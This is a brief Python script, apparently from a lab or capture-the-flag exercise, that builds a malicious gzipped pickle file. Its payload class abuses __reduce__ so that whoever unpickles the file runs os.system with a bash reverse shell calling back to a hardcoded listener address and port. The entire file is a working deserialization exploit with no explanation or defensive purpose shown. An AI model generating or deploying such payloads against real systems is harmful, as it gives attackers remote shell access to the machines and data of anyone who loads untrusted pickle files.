#!/usr/bin/env python3
import pickle
import gzip
import os

LHOST = "10.10.14.215"
LPORT = 8888

def create_malicious_pickle():
    print("[*] Creating malicious pickle file...")

    class EvilPayload:
        def __reduce__(self):
            return (os.system, (f"bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1'",))

    payload = EvilPayload()
    target_path = "./malicious.pickle.gz"

    try:
        with gzip.open(target_path, "wb") as f:
            pickle.dump(payload, f)

        print(f"[+] Created: {target_path}")
        print(f"[+] File size: {os.path.getsize(target_path)} bytes")

        return target_path

    except Exception as e:
        print(f"[-] Error: {e}")
        return None

if __name__ == "__main__":
    create_malicious_pickle()
